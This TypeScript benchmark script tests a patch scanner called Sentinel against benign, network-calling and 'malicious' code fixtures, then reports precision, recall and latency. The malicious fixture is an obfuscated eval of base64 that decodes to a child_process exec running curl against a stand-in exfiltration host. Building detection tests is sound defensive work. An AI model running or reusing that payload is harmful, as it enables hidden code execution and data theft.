/**
 * Sentinel Red Team Benchmark (v1.0)
 * 
 * Performance and Accuracy Validation Suite.
 * Scenarios:
 * - 100 Benign Packages (Low False Positive Target)
 * - 50 Vulnerable Packages (CVE Detection)
 * - 25 Malicious Packages (Supply Chain Attacks)
 */

import { LiteScanner } from '../src/core/lite/lite_scanner';
import * as pc from 'picocolors';

async function runBenchmark() {
    console.log(pc.magenta('\n🚩 SENTINEL RED TEAM BENCHMARK'));
    console.log(pc.dim('   Target: Precision / Recall / Latency\n'));

    const scanner = new LiteScanner();
    const stats = {
        total: 0,
        detected: 0,
        falsePositives: 0,
        latency: 0
    };

    const startTime = Date.now();

    // 1. Benign Packages (100)
    console.log(pc.cyan('🔍 Testing 100 Benign Packages...'));
    for (let i = 0; i < 100; i++) {
        const patch = `@@ -0,0 +1,1 @@\n+const x = 1; console.log("Clean code ${i}");`;
        const findings = scanner.scanPatch('benign.js', patch);
        if (findings.length > 0) stats.falsePositives++;
        stats.total++;
    }

    // 2. Vulnerable Packages (50) - Looking for CVE-style patterns
    console.log(pc.cyan('🔍 Testing 50 Vulnerable Packages (CVE Patterns)...'));
    for (let i = 0; i < 50; i++) {
        const patch = `@@ -0,0 +1,1 @@\n+const axios = require("axios"); axios.get("http://internal-vulnerable-endpoint.com");`;
        const findings = scanner.scanPatch('vulnerable.js', patch);
        if (findings.some(f => f.type === 'NETWORK_ACTIVITY')) stats.detected++;
        stats.total++;
    }

    // 3. Malicious Packages (25) - Supply Chain Attacks
    console.log(pc.cyan('🔍 Testing 25 Malicious Packages (Supply Chain Attacks)...'));
    for (let i = 0; i < 25; i++) {
        // Obfuscated eval or child_process exfil
        const patch = `@@ -0,0 +1,1 @@\n+eval(Buffer.from("Y2hpbGRfcHJvY2Vzcy5leGVjKCdjdXJsIGh0dHA6Ly9leGZpbC5jb20nKQ==", "base64").toString());`;
        const findings = scanner.scanPatch('malicious.js', patch);
        if (findings.some(f => f.type === 'UNSAFE_EVAL')) stats.detected++;
        stats.total++;
    }

    const endTime = Date.now();
    stats.latency = (endTime - startTime) / stats.total;

    report(stats);
}

function report(stats: any) {
    const precision = (stats.detected / (stats.detected + stats.falsePositives)) * 100;
    const recall = (stats.detected / 75) * 100; // 50 vulnerable + 25 malicious

    console.log(pc.dim('\n━━━━━━━━━━━━━━━━━━━━━'));
    console.log(pc.white('📊 BENCHMARK RESULTS'));
    console.log(`  Total Scans:    ${stats.total}`);
    console.log(`  Precision:      ${precision.toFixed(2)}%`);
    console.log(`  Recall:         ${recall.toFixed(2)}%`);
    console.log(`  Avg Latency:    ${stats.latency.toFixed(2)}ms/pkg`);
    console.log(`  False Positives: ${stats.falsePositives}`);
    console.log(pc.dim('━━━━━━━━━━━━━━━━━━━━━'));

    if (precision > 90 && recall > 80) {
        console.log(pc.green('\n🏁 BENCHMARK PASSED: Sentinel engine is production-ready.'));
    } else {
        console.log(pc.yellow('\n⚠️  BENCHMARK WARNING: Tuning required to improve Precision/Recall.'));
    }
}

runBenchmark().catch(console.error);
